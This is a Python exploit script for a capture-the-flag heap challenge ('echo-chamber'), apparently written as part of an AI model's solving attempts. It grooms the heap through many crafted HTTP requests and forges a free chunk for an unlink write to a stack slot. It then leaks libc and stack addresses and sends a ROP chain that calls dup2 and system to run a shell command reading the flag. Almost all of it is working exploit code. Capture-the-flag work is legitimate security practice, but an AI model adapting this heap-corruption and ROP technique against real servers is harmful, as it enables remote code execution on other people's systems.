#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import re
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

N = 8
SRC_MARK = b"C52SRC!!"
TRIG_MARK = b"C52TRIGMARK"
VICTIM_LEN = 0x220
VICTIM_PRIME = 0x3F
SOURCE_TO_VICTIM = 0x50
VICTIM_TO_TRIGGER = 0x220


def p64(x: int) -> bytes:
    return struct.pack("<Q", x & ((1 << 64) - 1))


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def new_source(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"POST /R52S{i:02d} HTTP/1.1\r\nContent-Length: -1\r\n\r\n".encode() + SRC_MARK)
    return s


def new_victim(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"POST /R52V{i:02d} HTTP/1.1\r\nContent-Length: {VICTIM_LEN}\r\n\r\n".encode() + b"V" * VICTIM_PRIME)
    return s


def new_trigger(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"GET /R52T{i:02d} HTTP/1.1\r\nX: ".encode() + TRIG_MARK + f"{i:02d}".encode() + b"\r\n")
    return s


def limited_blocked_post(path: str, body_len: int, initial: bytes = b"") -> socket.socket:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, int(os.environ.get("OLD_RCVBUF", "0x800"), 0))
    if hasattr(socket, "TCP_WINDOW_CLAMP"):
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, int(os.environ.get("OLD_WINDOW_CLAMP", "0x1000"), 0))
    s.settimeout(5)
    s.connect(("127.0.0.1", p9.PORT))
    s.sendall(f"POST {path} HTTP/1.1\r\nContent-Length: {body_len}\r\n\r\n".encode() + initial)
    return s


def recv_some(sock: socket.socket, timeout: float = 5.0) -> bytes:
    out = bytearray()
    end = time.time() + timeout
    sock.settimeout(0.15)
    while time.time() < end:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            continue
        except OSError:
            break
        if not c:
            break
        out += c
        if b"SEKAI{" in out:
            end = min(end, time.time() + 0.5)
    return bytes(out)


def recv_body_prefix(sock: socket.socket, want: int, timeout: float = 2.0) -> bytes:
    if os.environ.get("PEEK_OLD", "1") != "0":
        end = time.time() + timeout
        sock.settimeout(0.05)
        need = want + 0x400
        last = b""
        while time.time() < end:
            try:
                data = sock.recv(need, socket.MSG_PEEK)
            except socket.timeout:
                continue
            if data:
                last = data
            if b"\r\n\r\n" in data:
                body = data.split(b"\r\n\r\n", 1)[1]
                if len(body) >= want:
                    return body
        if b"\r\n\r\n" not in last:
            raise RuntimeError("old victim peek missing HTTP header")
        return last.split(b"\r\n\r\n", 1)[1]

    out = bytearray()
    end = time.time() + timeout
    sock.settimeout(0.05)
    while time.time() < end and len(out) < want + 0x200:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            continue
        if not c:
            break
        out += c
        if b"\r\n\r\n" in out:
            body = bytes(out).split(b"\r\n\r\n", 1)[1]
            if len(body) >= want:
                return body
    if b"\r\n\r\n" not in out:
        raise RuntimeError("old victim prefix missing HTTP header")
    return bytes(out).split(b"\r\n\r\n", 1)[1]


def build_stage2(data_slot: int, trigger_size: int = 0x35) -> bytes:
    # Source body S, victim body P=S+0x50, trigger Header chunk T=P+0x220.
    P = SOURCE_TO_VICTIM
    T = P + VICTIM_TO_TRIGGER
    prev_size = VICTIM_TO_TRIGGER
    span_len = T + 0x10
    buf = bytearray(b"C" * span_len)

    # Preserve the victim Content-Length header and body chunk shape.
    buf[0x10:0x18] = p64(0)
    nonmain = 0 if os.environ.get("NO_NONMAIN_META") else 0x4
    fake_nonmain = 0 if os.environ.get("NO_NONMAIN_FAKE") else 0x4
    buf[0x18:0x20] = p64(0x41 | nonmain)
    buf[0x20:0x28] = p64(0)
    buf[0x28:0x30] = p64(0)
    body_hdr = P - 0x10
    buf[body_hdr:body_hdr + 8] = p64(0)
    buf[body_hdr + 8:body_hdr + 16] = p64(0x231 | nonmain)

    # Fake free chunk starts at victim body P.  The target stack slot already
    # contains P, so both unlink checks alias it without encoding P in payload.
    buf[P + 0x00:P + 0x08] = p64(0)
    buf[P + 0x08:P + 0x10] = p64(prev_size | fake_nonmain)
    buf[P + 0x10:P + 0x18] = p64(data_slot - 0x18)
    buf[P + 0x18:P + 0x20] = p64(data_slot - 0x10)
    buf[P + 0x20:P + 0x28] = p64(0)
    buf[P + 0x28:P + 0x30] = p64(0)

    # Make free(trigger) consolidate backward into the fake P chunk.
    buf[T + 0x00:T + 0x08] = p64(prev_size)
    buf[T + 0x08:T + 0x10] = p64(trigger_size & ~1)
    return bytes(buf)


def dup2_sweep_chain(libc_base: int, maps, proc_pid: int, cmd_addr: int) -> bytes:
    libc = ROOT / "handout" / "pwn_echo-chamber" / "libc.so.6"
    system_addr = libc_base + p5.symbol_offset(libc, "system", 0x51240)
    dup2_addr = libc_base + p5.symbol_offset(libc, "dup2", 0xFE600)
    pop_rdi = p5.find_gadget(proc_pid, maps, b"\x5f\xc3")
    pop_rsi = p5.find_gadget(proc_pid, maps, b"\x5e\xc3")
    ret = p5.find_gadget(proc_pid, maps, b"\xc3")
    words: list[int] = [ret]
    for fd in range(3, 80):
        words += [pop_rdi, fd, pop_rsi, 1, dup2_addr]
    words += [ret, pop_rdi, cmd_addr, system_addr]
    return b"".join(p64(x) for x in words)


def single_fd_chain(libc_base: int, maps, proc_pid: int, cmd_addr: int, fd: int) -> bytes:
    libc = ROOT / "handout" / "pwn_echo-chamber" / "libc.so.6"
    system_addr = libc_base + p5.symbol_offset(libc, "system", 0x51240)
    dup2_addr = libc_base + p5.symbol_offset(libc, "dup2", 0xFE600)
    pop_rdi = p5.find_gadget(proc_pid, maps, b"\x5f\xc3")
    pop_rsi = p5.find_gadget(proc_pid, maps, b"\x5e\xc3")
    ret = p5.find_gadget(proc_pid, maps, b"\xc3")
    words = [ret, pop_rdi, fd, pop_rsi, 1, dup2_addr, ret, pop_rdi, cmd_addr, system_addr]
    return b"".join(p64(x) for x in words)


def run_once(verbose: bool = False) -> bytes:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    hb = int(os.environ.get("ECHO_HEAP_BASE", "0x55555555a000"), 0)
    old_len = int(os.environ.get("OLD_VICTIM_LEN", "0x10000"), 0)
    old_tail = int(os.environ.get("OLD_VICTIM_TAIL", "0x800"), 0)
    p9.VICTIM_LEN = old_len
    p9.VICTIM_PRIME = old_len - old_tail
    p9.P_TO_A_CHUNK = old_len
    p9.P_TO_B_CHUNK = old_len + 0x40
    with tempfile.TemporaryDirectory(prefix="echo-p52rop-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            p9.prespawn()
            old_source_body = hb + 0x2740
            old_victim_body = old_source_body + p9.SOURCE_TO_VICTIM

            old_source = p9.blocked_post("/SRC23", -1, p9.SRC_MARKER)
            socks.append(old_source)
            time.sleep(0.03)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLA{i}", 0x400, b"A"))
                time.sleep(0.005)
            old_victim = limited_blocked_post("/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME)
            socks.append(old_victim)
            time.sleep(0.03)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLB{i}", 0x400, b"B"))
                time.sleep(0.005)
            old_trigger = p9.two_header_trigger()
            socks.append(old_trigger)
            time.sleep(0.05)
            for i in range(7):
                socks.append(p9.blocked_post(f"/FILLC{i}", 0x400, b"C"))
                time.sleep(0.005)
            time.sleep(0.2)

            old_payload = p9.build_payload(old_source_body, old_victim_body)
            old_source.sendall(old_payload[len(p9.SRC_MARKER) :])
            time.sleep(0.05)
            old_trigger.sendall(b"\r\n")
            p9.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
            if proc.poll() is not None:
                raise RuntimeError(proc.stderr.read().decode(errors="replace"))

            sources = []
            victims = []
            triggers = []
            for i in range(N):
                sources.append(new_source(i)); socks.append(sources[-1]); time.sleep(0.025)
            for i in range(N):
                victims.append(new_victim(i)); socks.append(victims[-1]); time.sleep(0.025)
            for i in range(N):
                triggers.append(new_trigger(i)); socks.append(triggers[-1]); time.sleep(0.025)
            time.sleep(0.5)

            trig_hits = []
            for i in range(N):
                for h in p5.find_bytes(proc.pid, TRIG_MARK + f"{i:02d}".encode()):
                    trig_hits.append((i, h - 0x22))

            # Leak stack slots for the role-batched workers.  The /proc mode is
            # a local integration diagnostic that avoids old-victim cleanup.
            if os.environ.get("USE_PROC_STACK"):
                old_body = p9.read_mem(proc.pid, old_victim_body, min(p9.VICTIM_LEN, 0x4000))
            else:
                old_victim.sendall(b"D" * (p9.VICTIM_LEN - p9.VICTIM_PRIME))
                prefix_need = int(os.environ.get("OLD_PREFIX_NEED", "0x1120"), 0)
                old_body = recv_body_prefix(old_victim, prefix_need, timeout=1.0)
            stack_hits = p9.scan_stack_ptrs(old_body)
            min_hits = N + 1
            if len(stack_hits) < min_hits:
                raise RuntimeError(f"too few stack leaks: {len(stack_hits)}")
            victim_slots = [0] * N
            for i in range(min(N, max(0, len(stack_hits) - N))):
                victim_slots[i] = stack_hits[N + i][1] - 0x28E0

            maps = p5.parse_maps(proc.pid)
            libc_base = p5.base_for(maps, "/libc.so.6")
            chal_base = p5.base_for(maps, "/chal")
            frames = p5.readn_frames(proc.pid, chal_base)
            victim_frames = [f for f in frames if int(f["length"]) == VICTIM_LEN and int(f["nread"]) == VICTIM_PRIME]
            if verbose:
                print(f"libc_base={libc_base:#x}")
                for i, slot in enumerate(victim_slots):
                    if slot:
                        print(f"leak V{i:02d} data_slot={slot:#x}")
                for f in victim_frames:
                    print(f"frame fd={int(f['fd'])} data={int(f['data']):#x} data_slot={int(f['data_slot']):#x}")

            # Use a thread-arena group; group 0..6 have source/victim/trigger in
            # the same arena, group 7 often spills to the main heap.
            group = int(os.environ.get("ECHO_GROUP", "0"), 0)
            data_slot = victim_slots[group]
            if not data_slot:
                raise RuntimeError(f"no stack leak for group {group}")
            stage2 = build_stage2(data_slot)
            sources[group].sendall(stage2[len(SRC_MARK) :])
            time.sleep(0.05)
            if os.environ.get("DEBUG_STAGE2"):
                maps2 = p5.parse_maps(proc.pid)
                t_candidates = [t for idx, t in trig_hits if idx == group]
                heap_ts = [t for t in t_candidates if (t & 0xFFF) == 0x7E0]
                if not heap_ts:
                    raise RuntimeError("debug could not find heap trigger")
                taddr = heap_ts[0]
                saddr = taddr - (SOURCE_TO_VICTIM + VICTIM_TO_TRIGGER)
                paddr = saddr + SOURCE_TO_VICTIM
                def q(addr: int) -> tuple[int, int]:
                    b = p9.read_mem(proc.pid, addr, 0x10)
                    return u64(b[:8]), u64(b[8:16])
                print(f"stage2 group={group} S={saddr:#x} P={paddr:#x} T={taddr:#x} data_slot={data_slot:#x}")
                print(f"  P_fake={q(paddr)} P_links={q(paddr+0x10)}")
                print(f"  body_hdr={q(paddr-0x10)} T_hdr={q(taddr)} Tnext={q(taddr+0x30)}")
                print(f"  data_slot_q={u64(p9.read_mem(proc.pid, data_slot, 8)):#x}")
            triggers[group].sendall(b"\r\n")
            p9.recv_until(triggers[group], b"Try Harder.\n", limit=0x1000)
            time.sleep(0.1)
            if proc.poll() is not None:
                raise RuntimeError("died during stage2 unlink: " + proc.stderr.read().decode(errors="replace"))

            # Confirm the retarget in local diagnostic mode.
            after = u64(p9.read_mem(proc.pid, data_slot, 8))
            expected = data_slot - 0x18
            if verbose:
                print(f"data_slot after={after:#x} expected={expected:#x}")
            if after != expected:
                raise RuntimeError(f"stage2 unlink missed: {after:#x} != {expected:#x}")

            victims[group].sendall(b"Z")
            time.sleep(0.05)
            # Need current rbp to compute saved RIP and command address.  In a
            # remote variant this is rbp=data_slot+0x20 from the leaked slot.
            rbp = data_slot + 0x20
            saved_rip = rbp + 8
            dummy_cmd = b"cat /app/flag.txt flag.txt 2>/dev/null\x00"
            vf = next((f for f in victim_frames if int(f["data_slot"]) == data_slot), None)
            fd = int(os.environ.get("VICTIM_FD", str(int(vf["fd"]) if vf else 38)), 0)
            chain0 = single_fd_chain(libc_base, maps, proc.pid, saved_rip, fd)
            cmd_addr = saved_rip + len(chain0)
            chain = single_fd_chain(libc_base, maps, proc.pid, cmd_addr, fd)
            payload = chain + dummy_cmd
            victims[group].sendall(payload)
            try:
                victims[group].shutdown(socket.SHUT_WR)
            except OSError:
                pass
            return recv_some(victims[group], timeout=6)
        finally:
            for s in socks:
                try:
                    s.close()
                except OSError:
                    pass
            if proc.poll() is None:
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                try:
                    proc.wait(timeout=1)
                except subprocess.TimeoutExpired:
                    pass


def main() -> int:
    tries = int(os.environ.get("TRIES", "3"))
    verbose = bool(os.environ.get("VERBOSE"))
    last = b""
    for i in range(tries):
        try:
            if verbose:
                print(f"attempt {i+1}/{tries}")
            out = run_once(verbose=verbose)
            last = out
            sys.stdout.buffer.write(out)
            sys.stdout.buffer.flush()
            if b"SEKAI{" in out:
                return 0
        except Exception as e:
            print(f"attempt {i+1} failed: {e}", file=sys.stderr)
            time.sleep(0.2)
    return 1 if last else 2


if __name__ == "__main__":
    raise SystemExit(main())
